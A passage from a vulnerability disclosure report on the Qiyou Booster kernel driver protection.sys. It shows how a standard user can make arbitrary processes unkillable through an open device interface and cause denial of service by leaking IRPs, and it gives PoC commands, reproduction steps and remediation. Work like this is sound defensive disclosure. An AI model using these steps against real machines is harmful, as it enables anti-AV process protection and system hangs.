4. On a match, `Info->Parameters->CreateHandleInformation.DesiredAccess` is zeroed entirely, not just `PROCESS_TERMINATE`. As a result, user-mode processes cannot obtain a usable handle to the target: `TerminateProcess`, `PROCESS_VM_READ`, `PROCESS_QUERY_INFORMATION`, etc. are all denied.

Note that the mechanism only intercepts **new handle creation**. A process that already holds a handle before protection is enabled can keep using it, and kernel-mode code or a driver calling `PsTerminateProcess` directly is not affected. It is therefore not a reliable protection mechanism, but an "anti-kill / anti-AV" primitive that any local user can abuse.

## 5. Why a standard user can exploit it

1. **The device is openable**: `IoCreateDevice` is called without a security descriptor; the measured SDDL is `O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)`. `Everyone` has `GENERIC_READ|GENERIC_WRITE`, and a standard user's `CreateFileW(L"\\\\.\\MyProtectionDriver", GENERIC_READ|GENERIC_WRITE, ...)` succeeds.
2. **No identity check**: the `protection.sys` import table has no `SeAccessCheck`, `SeTokenIsAdmin`, `PsReferencePrimaryToken`, `ZwQueryInformationToken`, `ExGetPreviousMode` or `RtlEqualSid`; the device is not created with `IoCreateDeviceSecure`; neither `IRP_MJ_CREATE` nor `IRP_MJ_WRITE` checks `RequestorMode` or the caller token.
3. **Commands operate on global state**: the `'e'` PID comes directly from user input and is stored in `g_TargetPid` before registering the callback; `'d'` unregisters the global callback. There is no "product processes only" whitelist and no "administrator only" restriction.
4. **The write IRP is never completed**: the dispatch routines do not call `IofCompleteRequest` or set `Irp->IoStatus.Status/Information`. This leaks a kernel object per write (reproducible from ordinary user mode) and prevents the driver from unloading.

Measured with the same local user:

| Operation | Result |
|-----------|--------|
| `CreateFileW(\\.\MyProtectionDriver, GENERIC_READ\|GENERIC_WRITE)` | Succeeds without administrator rights |
| Write `'e' + PID`, then `OpenProcess(PROCESS_TERMINATE)` + `TerminateProcess` on the target | Denied, `GetLastError() = 5 (ACCESS_DENIED)` |
| Write `'d'`, then `TerminateProcess` again | Succeeds |
| Write and do not close the handle | The process blocks on `CloseHandle`/exit; `sc stop MyProtectionDriver` stays in `STOP_PENDING` |

## 6. IRP leak and denial of service

`sub_1400012F0` (create), `sub_1400012D0` (close), `sub_140001260` (write) and `sub_140001310` (default) all "print a DbgPrint line and return 0". Under the WDM contract a dispatch routine must, before returning:

- set `Irp->IoStatus.Status` and `Irp->IoStatus.Information`;
- call `IofCompleteRequest(Irp, IO_NO_INCREMENT)`;
- or return `STATUS_PENDING` and complete the IRP later.

The driver does none of these. Observed behaviour:

1. `WriteFile` itself may return success (the I/O manager sees a non-`STATUS_PENDING` return and returns to the caller), but the IRP remains uncompleted.
2. `CloseHandle`/process exit blocks while waiting for the file object's reference count to reach zero — the leaked write IRP still holds a file/device object reference.
3. `sc stop MyProtectionDriver` enters `DriverUnload` → `IoDeleteDevice`, but the leaked IRP holds DeviceObject/DriverObject references, so the SCM never sees `STOPPED`; the service remains in `STOP_PENDING`.
4. Repeating `open + write + no close` from multiple processes/handles accumulates leaked IRPs and handles; enough of them can exhaust non-paged pool or trigger a bugcheck (the PoC's `leak` command targets this path; test only in a snapshot VM, starting with small counts).
5. In one test the writing process exited by itself after about 10 minutes (exit code 0); during that time `taskkill` reported "no running instance of the task" and even `TerminateProcess` with `SeDebugPrivilege` returned 5. The driver service remained unable to stop.

> [Figure: After a write, the protected process cannot be terminated with taskkill (access denied). The `sc stop` → `STOP_PENDING` state was observed but is not visible in this cropped screenshot.]
>
> ![image-20261219160214384](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160214384.png)

## 7. Additional defect: DbgPrint("%s") out-of-bounds read

`sub_140001260` executes:

```c
DbgPrint("__mypro_:Message received: size: %u, msg: %s\n", length, buffer);
```

`buffer` is the `METHOD_BUFFERED` `SystemBuffer`, whose length is user-controlled and is not guaranteed to end with `NUL`. `%s` reads until it finds a `NUL`, potentially past the `SystemBuffer` allocation into adjacent pool memory. The impact depends on whether debug output is enabled and whether a kernel debugger or ETW consumer is attached; even without one, a cross-page read may trigger a bugcheck. This is a low-severity issue but should be fixed together with the DoS surface.

## 8. Root cause

1. `\Device\MyProtectionDriver` is created with plain `IoCreateDevice` (no security descriptor, no `IoCreateDeviceSecure`); the default DACL grants `0x1201bf` to `Everyone`, so a standard user can open it with `GENERIC_READ|GENERIC_WRITE`.
2. The `IRP_MJ_WRITE` `'e'+PID` / `'d'` commands modify the global `g_TargetPid`/`g_CallbackHandle` directly, with no caller identity check and no target-PID whitelist.
3. The dispatch routines do not complete their IRPs; each write leaks kernel objects, hanging the writer and preventing driver unload.
4. `DbgPrint("%s", SystemBuffer)` is not length-bounded, creating a kernel pool out-of-bounds read.
5. The driver is distributed with a WHQL signature and loads on default Windows, which makes it a viable bring-your-own-vulnerable-driver (BYOVD) component.

## 9. Remediation

1. Create `\Device\MyProtectionDriver` with `IoCreateDeviceSecure` and an SDDL that allows only SYSTEM and Administrators, e.g. `D:P(A;;GA;;;SY)(A;;GA;;;BA)`. A process-protection control interface should not be exposed to ordinary users.
2. Validate the caller in `IRP_MJ_CREATE` and `IRP_MJ_WRITE`: for `RequestorMode == UserMode`, check the token with `SeAccessCheck`/`SeTokenIsAdmin`, or verify the calling image's signature/path and allow only Qiyou's own elevated service process.
3. Remove the "arbitrary PID" semantics: allow protection only for a product-owned whitelist of processes (validated by image path/signature), and restrict the target PID to the product's own child processes. Do not take the PID directly from user input.
4. Complete every IRP: set `Irp->IoStatus.Status`/`Information` and call `IofCompleteRequest`, or move to KMDF `WdfRequestComplete`/I/O queues to avoid omissions caused by mixing WDM and KMDF.
5. Replace `DbgPrint` with `%.*s` (explicit length) or copy to a NUL-terminated local buffer; disable debug output in release builds.
6. Enforce strict length validation for `'e'`/`'d'` (only 1 or 5 bytes) and reject other lengths and trailing data.
7. If the product genuinely needs "prevent the game process from being terminated", fix the protected object to the product's own processes, unregister the callback reliably on unload, and handle registration failure, altitude collisions and duplicate registration.

# Affected Versions and Distribution Verification

(This is a local kernel-driver vulnerability with no remote asset; this section corresponds to the template's "victim asset sample" and documents that the current release still ships the same driver.)

Tested sample:

| Item | Value |
|------|-------|
| Product | Qiyou Booster (奇游加速器) |
| Tested version | 7.4.1.337 |
| Installer | `QiYouInstaller_7.4.1_337_channel10.exe`, 110,614,056 bytes |
| Installer SHA-256 | `6db6a03d423d3a3e8a093a594c6f0b7bc978826abe519356a44ba8ab5eaaac45` |
| Installer signature | Authenticode Valid, CN=Chengdu Junyun Technology Co., Ltd. |
| Driver path inside installer | `driver\driver_x64\protection.sys` |
| Driver size | 20,632 bytes (x64) |
| Driver SHA-256 | `c132c3329484ab92e8eea9f8cadd45ce49313af7be421f01310ad4fdbd93dd73` |
| PE timestamp | 2025-07-07 16:42:29 UTC |
| PDB path | `E:\work_gitee\ProtectProcessByKernel\x64\Win8.1Release\protection.pdb` |
| Digital signature | Valid, `CN="Microsoft Windows Hardware Compatibility Publisher"` (WHQL; certificate validity 2024-10-11 to 2025-10-09, timestamped) |
| Service name | `MyProtectionDriver` (UTF-16 string in `QiYou.exe`) |
| Device/symbolic link | `\Device\MyProtectionDriver` / `\DosDevices\MyProtectionDriver` (user mode `\\.\MyProtectionDriver`) |
| Trigger condition | Running Qiyou Booster (`QiYou.exe`, `requireAdministrator` manifest) installs and starts the driver through the built-in `drivermanger` (`InstallDriver`/`StartDriver`); alternatively an administrator can register it with `sc create MyProtectionDriver type= kernel start= demand binPath= <path>\protection.sys` and `sc start`. The device name is hard-coded; the service name does not affect behaviour |
| Analysis database | IDA database `protection.sys.id0/.id1/.id2/.nam/.til` (ImageBase 0x140000000; the `sub_1400xxxxx` names in this report are the IDA function names/addresses) |

Distribution check performed on 2026-12-19:

- `7za l QiYouInstaller_7.4.1_337_channel10.exe` lists `driver\driver_x64\protection.sys` (20,632 bytes, 2026-06-09 14:58:24), alongside `driver\driver_arm64\` and `driver\driver_x86\`;
- the driver extracted from the installer has SHA-256 `c132c3329484ab92e8eea9f8cadd45ce49313af7be421f01310ad4fdbd93dd73`, **byte-identical** to the analysed sample;
- `QiYou.exe` (46,029,352 bytes) inside the installer contains the UTF-16 strings `MyProtectionDriver`, `protection.sys`, `\\.\MyProtectionDriver`, `driver_x64\`, `driver_x86\`, `drivermanger: InstallDriver`, `drivermanger: StartDriver`, `drivermanger: StopService` and `drivermanger: RemoveDriver`, confirming that the product itself installs, starts, stops and removes the driver;
- `QiYou.exe` has a `requireAdministrator` manifest, so it has the administrator rights needed to load the driver when the product is installed or started.

> [Figure: Installed driver directory and the protection.sys signature]
>
> ![image-20261219154947419](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219154947419.png)

> [Figure: Get-FileHash of protection.sys]
>
> ![image-20261219155018487](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219155018487.png)

> [Figure: Service configuration/status, signature and hash; the last command is `sc stop` (the STOP_PENDING result is not visible in this crop)]
>
> ![image-20261219160838540](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160838540.png)

> [Figure: sc qc / sc query for MyProtectionDriver, signature and hash]
>
> ![image-20261219160013277](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160013277.png)

Conclusion: **release 7.4.1.337 still ships a byte-identical `protection.sys`**, so this is not a historical file that only affects old versions. The driver carries a Microsoft WHQL signature and loads on default Windows without test signing, which makes it a viable BYOVD component.

# Reproduction Steps and Evidence

Environment: Windows 10/11 x64; one standard user account (not a member of Administrators) for the attack steps, and one administrator account for installing/loading the driver and cleanup. Use a VM snapshot: the IRP leak prevents normal driver unload and usually requires a reboot to recover.

1. Install or load the driver.

If Qiyou Booster has been installed and run once, the product has already installed the `MyProtectionDriver` service; skip to step 2. Otherwise, as an administrator, copy `driver\driver_x64\protection.sys` from the installer (same SHA-256 as the sample) to `C:\Windows\System32\drivers\protection.sys`, then register and start it:

```
sc create MyProtectionDriver type= kernel start= demand binPath= C:\Windows\System32\drivers\protection.sys
sc start MyProtectionDriver
sc qc MyProtectionDriver
```

`sc qc` should show `BINARY_PATH_NAME` pointing to `protection.sys` and `START_TYPE : 3 DEMAND_START`; after `sc start`, `STATE : 4 RUNNING`. If it reports 1073 "service already exists", the product has already registered the service; skip the create step.

2. Confirm the driver and device.

```
sc query MyProtectionDriver
powershell -c "(Get-AuthenticodeSignature 'C:\Windows\System32\drivers\protection.sys').SignerCertificate.Subject"
powershell -c "(Get-FileHash 'C:\Windows\System32\drivers\protection.sys' -Algorithm SHA256).Hash"
```

The signer subject should be `Microsoft Windows Hardware Compatibility Publisher` and the hash should be `C132C3329484AB92E8EEA9F8CADD45CE49313AF7BE421F01310AD4FDBD93DD73`.

3. Confirm from a standard user that the device is writable.

```
poc_qiyou_protection.exe info
```

Expected:

```
[*] CreateFileW(RW) = 00000000000000XX  err=0
设备 SDDL: O:BAG:SYD:(A;;0x1201bf;;;WD)(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1200a9;;;RC)
[*] 本进程可读写该设备 —— 无需管理员权限
```

This shows that a standard user can open the device. For the final submission, run this from a non-elevated `cmd` (the console should not be titled "Administrator") and include a `whoami /groups` screenshot showing that the Administrators group is absent or deny-only. The device SDDL is the authoritative access-control evidence: it grants `0x1201bf` to `Everyone`.

> Note on the PoC output: an older build used `vwprintf` directly and the Chinese text was truncated at the first non-ASCII character under the default CRT locale, leaving only prefixes such as `[*]` or `[+]`. The bundled build uses `WriteConsoleW` for the console and UTF-8 for redirected output and the log file, and appends a UTF-8 log (`poc_qiyou_protection.log`) next to the executable.

4. Protect an arbitrary process and try to terminate it.

```
poc_qiyou_protection.exe demo
```

Expected:

```
[*] 受害进程 PID = <pid>
[*] 保护受害进程...
[+] WriteFile(5 字节) ok=1 err=0
[*] OpenProcess(PROCESS_TERMINATE) = ... err=...
[*] TerminateProcess 结果 ok=0 err=5  <- expected denial (5)
[*] 解除保护...
[+] WriteFile(1 字节) ok=1 err=0
[*] 再次 OpenProcess = ...
[*] 再次 TerminateProcess ok=1 err=0  <- expected success
```

`OpenProcess` may itself return success (`err=0`) because the driver only clears the new handle's `DesiredAccess`; the handle can still be created. The decisive check is the subsequent `TerminateProcess` returning `5 (ACCESS_DENIED)`. If `OpenProcess` also returns 5, the interception is working as well. `protect`/`unprotect` run in child processes because the writer blocks on the uncompleted IRP; `spawn_self(arg, 1500)` waits only 1.5 seconds and then the parent continues.

> [Figure: Full demo run — TerminateProcess denied while protected and successful after unprotect]
>
> ![image-20261219160129414](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160129414.png)

5. Trigger the IRP-leak denial of service.

Trigger condition: the driver is loaded and a standard user successfully performs one `WriteFile` on `\\.\MyProtectionDriver` (any length; one byte `'d'` or five bytes `'e'+PID`). Opening/closing only (`info`, no write) does not trigger it. After the write, the writing process blocks on exit/`CloseHandle`; an administrator's `sc stop` then remains in `STOP_PENDING`.

Minimal reproduction in a snapshot VM, as a standard user:

```
poc_qiyou_protection.exe unprotect          # sends one byte 'd'; the process then blocks
```

or:

```
poc_qiyou_protection.exe protect <any live PID>   # sends five bytes 'e'+PID
```

In a separate administrator window:

```
sc stop MyProtectionDriver
sc query MyProtectionDriver
```

`sc query` should show `STATE : 4 STOP_PENDING`. To test accumulation, start with a small count:

```
poc_qiyou_protection.exe leak 100
```

Observed behaviour:

- the writing process blocks on `CloseHandle`/exit: `tasklist | findstr poc_qiyou_protection` still shows it, and `taskkill /F /PID <pid>` reports "no running instance of the task" or access denied; even `TerminateProcess` with `SeDebugPrivilege` returns 5;
- `sc query MyProtectionDriver` still shows `RUNNING` before the stop;
- after `sc stop MyProtectionDriver`, the service stays in `STOP_PENDING` and does not return to `STOPPED`;
- a reboot is required to recover.

> [Figure: After a write, taskkill is denied; the `sc stop` → `STOP_PENDING` result should be captured separately]
>
> ![image-20261219160214384](./Qiyou_Booster_protection.sys_MyProtectionDriver_EN.assets/image-20261219160214384.png)

6. Cleanup.

After a reboot (or if the leak was not triggered), run as an administrator:

```
sc stop MyProtectionDriver
sc delete MyProtectionDriver
```

If `MyProtectionDriver` is the original service installed by the product, do not delete it; stop it only. If this round created it with `sc create`, delete the service and remove `C:\Windows\System32\drivers\protection.sys`. The tests above only protected a self-created `victim` process; no real business process was protected or terminated.

**Evidence files** (all bundled in this folder):

- Driver (x64, tested sample; byte-identical to `driver\driver_x64\protection.sys` in the installer): [x64/protection.sys](./x64/protection.sys)
- PoC source: [PoC/poc_qiyou_protection.c](./PoC/poc_qiyou_protection.c)
- Compiled x64 PoC: [PoC/poc_qiyou_protection.exe](./PoC/poc_qiyou_protection.exe)
- Demonstration video: [Qiyou_protection_demo.mp4](./Qiyou_protection_demo.mp4)
- Full run log: generated by the PoC as `poc_qiyou_protection.log` (UTF-8 with BOM) next to the executable
- IDA database: `protection.sys.id0/.id1/.id2/.nam/.til` (in the parent `奇游` directory on the analysis machine)

# Relationship to Existing CVEs

As of 2026-12-19, NVD keyword searches for `Qiyou`, `QiYou` and `protection.sys` return no matching CVE, and a GitHub repository search for `Qiyou protection.sys` returns no matching project. No public report describing this specific `\\.\MyProtectionDriver` interface was found. The driver appears to be based on a public `ObRegisterCallbacks` process-protection sample; the vulnerability is in the product's integration (default device DACL, arbitrary-PID command, missing IRP completion).

| CVE | Product / driver | Description | Relationship |
|-----|------------------|-------------|--------------|
| None found | — | — | No matching CVE in the NVD keyword searches above |

# References

1. Vendor website: https://www.qiyou.cn
2. Installer used for this report: https://static.qiyou.cn/upload/20261126150845/client_channel/QiYouInstaller_7.4.1_337_channel10.exe
3. Microsoft `ObRegisterCallbacks` documentation: https://learn.microsoft.com/windows-hardware/drivers/ddi/wdm/nf-wdm-obregistercallbacks
4. CWE-732: Incorrect Permission Assignment for Critical Resource: https://cwe.mitre.org/data/definitions/732.html
5. CWE-862: Missing Authorization: https://cwe.mitre.org/data/definitions/862.html
6. CWE-772: Missing Release of Resource after Effective Lifetime: https://cwe.mitre.org/data/definitions/772.html
